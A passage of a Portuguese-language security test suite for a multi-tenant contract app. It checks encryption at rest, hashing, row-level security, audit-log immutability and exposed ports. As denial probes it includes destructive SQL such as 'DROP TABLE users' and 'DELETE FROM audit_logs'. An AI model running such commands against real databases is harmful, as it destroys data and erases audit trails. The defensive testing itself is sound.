  const ed = await http('PUT', `/api/contracts/${pending}/text`, { token: at.token, body: { text: `Contrato revisado ${RUN}. O vendedor declara ser o dono do aparelho e recebe o valor combinado.` } });
  ok(ed.status === 200 && /\/assinar\//.test(ed.json?.signUrl ?? ''), `atendente edita contrato aguardando e recebe link novo (${ed.status})`);
  ok(scalar(`SELECT "signTokenHash" FROM contracts WHERE id = '${pending}'`) !== tok0, 'o link antigo deixou de valer (token trocado)');
  ok(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'contract.edited' AND "entityId" = '${pending}'`) !== '0', 'edição registrada na auditoria');
  const other = await http('DELETE', `/api/contracts/${pending}`, { token: at.token });
  ok(other.status === 403, `atendente não exclui contrato (${other.status})`);
  const purchase = scalar(`SELECT "purchaseId" FROM contracts WHERE id = '${pending}'`);
  const del = await http('DELETE', `/api/contracts/${pending}`, { token: ow.token });
  ok(del.status === 200 && scalar(`SELECT count(*) FROM purchases WHERE id = '${purchase}'`) === '0', `gestor exclui o aguardando e a compra junto (${del.status})`);
  ok(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'contract.deleted' AND "entityId" = '${pending}'`) !== '0', 'exclusão registrada na auditoria (a trilha não se apaga)');
  const foreign = scalar(`SELECT id FROM contracts WHERE tenant_id <> '${tid}' LIMIT 1`);
  if (foreign) ok((await http('DELETE', `/api/contracts/${foreign}`, { token: ow.token })).status === 404, 'contrato de outra loja: não encontrado');
});

/* ======== Dados cifrados em repouso ======== */

await test('Criptografia', 'Dados pessoais não ficam em claro no banco, no cache nem nos logs', 'AES-256-GCM na aplicação antes de gravar; logs com redação', async () => {
  const list = (await http('GET', '/api/sellers?pageSize=3', { token: owner.token })).json?.items ?? [];
  const needles = [];
  for (const s of list) {
    const full = (await http('GET', `/api/sellers/${s.id}`, { token: owner.token })).json ?? {};
    const cpf = String(full.cpf ?? '');
    needles.push(cpf.replace(/\D/g, ''), cpf, String(full.phone ?? '').replace(/\D/g, ''), full.email, full.address && full.address.length >= 10 ? full.address : null, full.rg);
  }
  const n = needles.filter((x) => x && String(x).length >= 6);
  ok(n.length >= 6, `${list.length} vendedores lidos pela API (CPF, telefone, endereço…) para procurar no armazenamento`);
  const db = dumpHits(n);
  ok(db === 0, `dump completo do banco: ${db} ocorrência(s) de CPF, telefone, e-mail ou endereço`, `dump do banco contém ${db} dado(s) pessoal(is) em claro`);
  const rc = redisHits(n);
  ok(rc === 0, `cache (Redis): ${rc} ocorrência(s)`);
  const logs = dlogs('api') + dlogs('web');
  const inLogs = n.filter((x) => logs.includes(x));
  ok(!inLogs.length, `logs da API e do nginx (${(logs.length / 1e6).toFixed(1)} MB): nenhum dado pessoal`, `logs contêm ${inLogs.length} dado(s) pessoal(is) em claro`);
  note('O nome do vendedor fica legível no banco por decisão de projeto (busca por nome); CPF, RG, telefone, e-mail e endereço são cifrados');
});

await test('Criptografia', 'Colunas sensíveis estão todas no formato cifrado', 'versão da chave + IV de 96 bits + tag de 128 bits em cada valor', async () => {
  const re = '^[A-Za-z0-9]{1,8}[.][A-Za-z0-9_-]{16}[.][A-Za-z0-9_-]{22}[.][A-Za-z0-9_-]*$';
  const rows = scalar(`SELECT f || '=' || n || '/' || bad FROM (
    SELECT f, count(*) n, count(*) FILTER (WHERE v !~ '${re}') bad FROM (
      SELECT 'cpf' f, "cpfEnc" v FROM sellers UNION ALL SELECT 'rg', "rgEnc" FROM sellers WHERE "rgEnc" IS NOT NULL
      UNION ALL SELECT 'telefone', "phoneEnc" FROM sellers UNION ALL SELECT 'email', "emailEnc" FROM sellers WHERE "emailEnc" IS NOT NULL
      UNION ALL SELECT 'endereco', "addressEnc" FROM sellers UNION ALL SELECT 'contrato', "textEnc" FROM contracts) x GROUP BY f) y ORDER BY 1`).split('\n');
  for (const r of rows) {
    const [f, rest] = r.split('=');
    const [total, bad] = rest.split('/').map(Number);
    ok(bad === 0, `${f}: ${total} valores cifrados`, `${f}: ${bad} de ${total} fora do formato cifrado`);
  }
  ok(scalar(`SELECT count(*) FROM sellers WHERE "cpfHash" !~ '^[0-9a-f]{64}$'`) === '0', 'busca por CPF usa índice cego HMAC-SHA256 (64 hex), nunca o CPF');
  ok(scalar(`SELECT count(*) FROM contracts WHERE "textEnc" LIKE '% %' OR "textEnc" LIKE '%CONTRATO%'`) === '0', 'texto dos contratos não aparece legível (nenhum espaço ou palavra no conteúdo gravado)');
});

await test('Criptografia', 'Todas as selfies e documentos no storage estão cifrados', 'arquivo recodificado e cifrado com AES-256-GCM antes de sair da API', async () => {
  const js = `
import { ListObjectsV2Command, GetObjectCommand, S3Client } from '@aws-sdk/client-s3';
const s3 = new S3Client({ region: process.env.S3_REGION ?? 'us-east-1', endpoint: process.env.S3_ENDPOINT, forcePathStyle: true, credentials: { accessKeyId: process.env.S3_ACCESS_KEY, secretAccessKey: process.env.S3_SECRET_KEY } });
const B = process.env.S3_BUCKET ?? 'armazene-aqui';
let token, total = 0, image = 0, lowEntropy = 0, badHeader = 0;
do {
  const page = await s3.send(new ListObjectsV2Command({ Bucket: B, Prefix: 'tenants/', ContinuationToken: token }));
  for (const o of page.Contents ?? []) {
    if (!o.Key.includes('/selfies/') && !o.Key.includes('/documents/')) continue;
    total++;
    const buf = Buffer.from(await (await s3.send(new GetObjectCommand({ Bucket: B, Key: o.Key }))).Body.transformToByteArray());
    if ((buf[0] === 0xff && buf[1] === 0xd8) || buf.subarray(1, 4).toString() === 'PNG' || buf.subarray(0, 4).toString() === 'RIFF' || buf.subarray(0, 4).toString() === '%PDF') image++;
    const v = buf.subarray(1, 1 + buf[0]).toString();
    if (!/^[a-z0-9]{1,8}$/i.test(v)) badHeader++;
    const f = new Array(256).fill(0); for (const b of buf.subarray(1 + buf[0] + 28)) f[b]++;
    const n = buf.length - 1 - buf[0] - 28; const H = -f.filter(Boolean).reduce((a, c) => a + (c / n) * Math.log2(c / n), 0);
    if (H < 7.5) lowEntropy++;
  }
  token = page.NextContinuationToken;
} while (token);
console.log(JSON.stringify({ total, image, lowEntropy, badHeader }));`;
  const r = dx('api', 'cd /app && node --input-type=module -', js);
  const j = JSON.parse(r.out.split('\n').pop() || '{}');
  if (!j.total) {
    note('nenhuma selfie no storage ainda');
    return SKIP;
  }
  ok(j.image === 0, `${j.total} selfies e documentos lidos direto do storage: nenhum é JPEG/PNG/WEBP/PDF legível`, `${j.image} de ${j.total} arquivos estão legíveis`);
  ok(j.badHeader === 0, 'todas começam com o cabeçalho de versão da chave');
  ok(j.lowEntropy === 0, 'conteúdo indistinguível de ruído (entropia ≥ 7,5 bits/byte)', `${j.lowEntropy} com entropia baixa`);
});

await test('Criptografia', 'Senhas e tokens de sessão ficam só como hash', 'Argon2id para senhas; SHA-256 para refresh tokens', async () => {
  ok(scalar(`SELECT count(*) FROM users WHERE "passwordHash" NOT LIKE '$argon2id$%'`) === '0', 'todas as senhas em Argon2id');
  const raw = decodeURIComponent(attSession.cookie.split('=')[1]);
  ok(scalar(`SELECT count(*) FROM refresh_tokens WHERE "tokenHash" = '${raw.replace(/'/g, '')}'`) === '0', 'o refresh token real não existe no banco');
  ok(scalar(`SELECT count(*) FROM refresh_tokens WHERE "tokenHash" = '${sha256(raw)}'`) === '1', 'só o SHA-256 dele está guardado');
  ok(dumpHits([C.admin.password, C.owner.password]) === 0, 'senhas de teste não aparecem em lugar nenhum do banco');
  const logs = dlogs('api') + dlogs('web');
  ok(![C.admin.password, C.owner.password, raw, admin.token].some((s) => logs.includes(s)), 'nem senhas, nem tokens de sessão aparecem nos logs');
});

await test('Criptografia', 'Link de assinatura não fica no banco nem nos logs', 'banco guarda só o SHA-256; URL do link é mascarada no log', async () => {
  if (!signToken) return SKIP;
  ok(dumpHits([signToken]) === 0, 'o token do link não existe no dump do banco');
  ok(scalar(`SELECT count(*) FROM contracts WHERE "signTokenHash" = '${sha256(signToken)}'`) === '1', 'só o hash do token está guardado');
  ok(!(dlogs('api') + dlogs('web')).includes(signToken), 'o token não aparece nos logs da API nem do nginx (vira :token)');
});

/* ======== Banco de dados ======== */

const tenantA = owner.user.tenantId;
const otherTenant = () => tenantB?.tenantId ?? scalar(`SELECT id FROM tenants WHERE id <> '${tenantA}' LIMIT 1`);

await test('Banco de dados', 'Sem loja definida, o banco não devolve nada', 'Row Level Security forçada (vale até se a API esquecer o filtro)', async () => {
  const out = scalar(`SELECT (SELECT count(*) FROM sellers) || ' ' || (SELECT count(*) FROM contracts) || ' ' || (SELECT count(*) FROM purchases) || ' ' || (SELECT count(*) FROM users) || ' ' || (SELECT count(*) FROM audit_logs)`, 'aq_app');
  const total = scalar(`SELECT (SELECT count(*) FROM sellers) || ' ' || (SELECT count(*) FROM contracts)`);
  ok(out === '0 0 0 0 0', `papel da API sem loja: vendedores, contratos, compras, usuários, auditoria = ${out}`, `papel da API vê linhas sem loja definida: ${out}`);
  note(`no banco existem ${total.split(' ')[0]} vendedores e ${total.split(' ')[1]} contratos`);
});

await test('Banco de dados', 'Loja A não lê nem altera linhas da loja B', 'política tenant_isolation (USING) por transação', async () => {
  const B = otherTenant();
  if (!B) return SKIP;
  const sql = `BEGIN; SELECT set_config('app.tenant_id', '${tenantA}', true);
    SELECT count(*) FROM price_entries WHERE tenant_id = '${B}';
    SELECT count(*) FROM tenants WHERE id = '${B}';
    WITH u AS (UPDATE price_entries SET "basePrice" = 1 WHERE tenant_id = '${B}' RETURNING 1) SELECT count(*) FROM u;
    WITH d AS (DELETE FROM price_entries WHERE tenant_id = '${B}' RETURNING 1) SELECT count(*) FROM d;
    ROLLBACK;`;
  const out = scalar(sql, 'aq_app').split(/\r?\n/).slice(-4).join(' ');
  const real = scalar(`SELECT count(*) FROM price_entries WHERE tenant_id = '${B}'`);
  ok(out === '0 0 0 0', `com a loja A definida: preços da loja B visíveis, loja B visível, linhas alteradas, linhas apagadas = ${out}`, `loja A alcançou dados da B: ${out}`);
  note(`a loja B tem ${real} preços no banco`);
});

await test('Banco de dados', 'Inserir linha em nome de outra loja é bloqueado', 'política WITH CHECK', async () => {
  const B = otherTenant();
  if (!B) return SKIP;
  const r = psql(`BEGIN; SELECT set_config('app.tenant_id', '${tenantA}', true); INSERT INTO tenant_counters (tenant_id) VALUES ('${B}'); ROLLBACK;`, 'aq_app');
  ok(r.code !== 0 && /row-level security/i.test(r.err), `INSERT com tenant_id de outra loja: ${r.err.split('\n')[0].replace(/^psql:[^:]*:\d+: /, '')}`, `INSERT não foi barrado pela RLS: ${r.err || r.out}`);
});

await test('Banco de dados', 'Trilha de auditoria não pode ser apagada nem alterada', 'UPDATE/DELETE/TRUNCATE revogados para os papéis da aplicação', async () => {
  for (const role of ['aq_app', 'aq_system']) {
    for (const [label, sql] of [['UPDATE', `UPDATE audit_logs SET action = 'apagado' WHERE id = (SELECT max(id) FROM audit_logs)`], ['DELETE', 'DELETE FROM audit_logs'], ['TRUNCATE', 'TRUNCATE audit_logs']]) {
      const r = psql(`${sql};`, role);
      ok(r.code !== 0 && /permission denied/i.test(r.err), `${role} ${label}: permissão negada`, `${role} conseguiu ${label} na auditoria`);
    }
  }
});

await test('Banco de dados', 'API não consegue mudar a estrutura do banco', 'papel da aplicação sem DDL, sem superusuário e sem bypass de RLS', async () => {
  const r1 = psql('CREATE TABLE sec_probe (i int);', 'aq_app');
  ok(r1.code !== 0 && /permission denied/i.test(r1.err), 'aq_app não cria tabelas');
  const r2 = psql('DROP TABLE users;', 'aq_app');
  ok(r2.code !== 0 && /must be owner|permission denied/i.test(r2.err), 'aq_app não apaga tabelas');
  const roles = scalar(`SELECT rolname || ':' || rolsuper || ':' || rolbypassrls || ':' || rolcreaterole || ':' || rolcreatedb FROM pg_roles WHERE rolname = 'aq_app'`);
  ok(roles === 'aq_app:false:false:false:false', 'aq_app não é superusuário, não ignora RLS, não cria papéis nem bancos');
});

/* ======== Rede ======== */

await test('Rede', 'Só as portas web ficam abertas para a internet', 'banco, cache, storage e API acessíveis só pela rede interna do Docker', async () => {
  if (!REMOTE || HOST.endsWith('trycloudflare.com')) {
    note('teste de portas roda contra a VPS (no túnel não há portas expostas)');
    return SKIP;
  }
  const probe = (port) => new Promise((res) => {
    const s = net.connect({ host: HOST, port, timeout: 3000 });
    s.on('connect', () => (s.destroy(), res(true))).on('timeout', () => (s.destroy(), res(false))).on('error', () => res(false));
  });
  for (const [port, label] of [[5432, 'Postgres'], [6379, 'Redis'], [9000, 'storage S3'], [9001, 'console do storage'], [3333, 'API direta'], [8080, 'nginx direto'], [8090, 'nginx alternativo']]) {
    ok(!(await probe(port)), `${label} (${port}): fechada`, `${label} (${port}): ABERTA para a internet`);
  }
  ok(await probe(443), 'HTTPS (443): aberta');
});

/* ---------------- Loja de teste para o ataque entre lojas ---------------- */

async function ensureTenantB() {
  let st = existsSync(STATE) ? JSON.parse(readFileSync(STATE, 'utf8')) : {};
  const key = BASE;
  if (st[key]) {
    const r = await login(st[key]);
    if (r.status === 200) return { ...st[key], tenantId: r.user.tenantId };
  }
  const d = () => String(Math.floor(Math.random() * 10));
  const cnpj = `${d()}${d()}.${d()}${d()}${d()}.${d()}${d()}${d()}/0001-${d()}${d()}`;
  const email = `isolamento-${RUN}@example.com`;
  const r = await http('POST', '/api/admin/tenants', {
    token: admin.token,
    body: { name: 'Loja de Teste · Isolamento', slug: `teste-isolamento-${RUN}`, legalName: 'Loja de Teste de Isolamento Ltda.', cnpj, address: 'Rua de Teste, 100', city: 'Fortaleza/CE', plan: 'ESSENCIAL', owner: { name: 'Teste de Isolamento', email } },
  });
  if (r.status !== 200) throw new Error(`não criou a loja de teste: ${r.status} ${r.text.slice(0, 120)}`);
  const temp = r.json.owner.temporaryPassword;
  const password = `Iso${randomBytes(12).toString('base64url')}9`;
  const s = await login({ email, password: temp });
  const ch = await http('POST', '/api/auth/change-password', { token: s.token, body: { current: temp, next: password } });
  if (ch.status !== 200) throw new Error(`não trocou a senha da loja de teste: ${ch.status}`);
  st = { ...st, [key]: { email, password, tenantId: r.json.tenant.id } };
  mkdirSync(dirname(STATE), { recursive: true });
  writeFileSync(STATE, JSON.stringify(st, null, 1));
  return st[key];
}

/* ---------------- Resultado ---------------- */

resetMine();
const summary = results.reduce((a, r) => ((a[r.status] = (a[r.status] ?? 0) + 1), a), { pass: 0, warn: 0, fail: 0, skip: 0 });
mkdirSync(OUT, { recursive: true });
writeFileSync(`${OUT}/results.json`, JSON.stringify({ base: BASE, myIp: MYIP, startedAt: started.toISOString(), finishedAt: new Date().toISOString(), summary, results }, null, 1));
console.log(`\n${summary.pass} passaram · ${summary.warn} com atenção · ${summary.fail} falharam · ${summary.skip} não se aplicam  →  ${OUT}/results.json`);
process.exit(summary.fail ? 1 : 0);
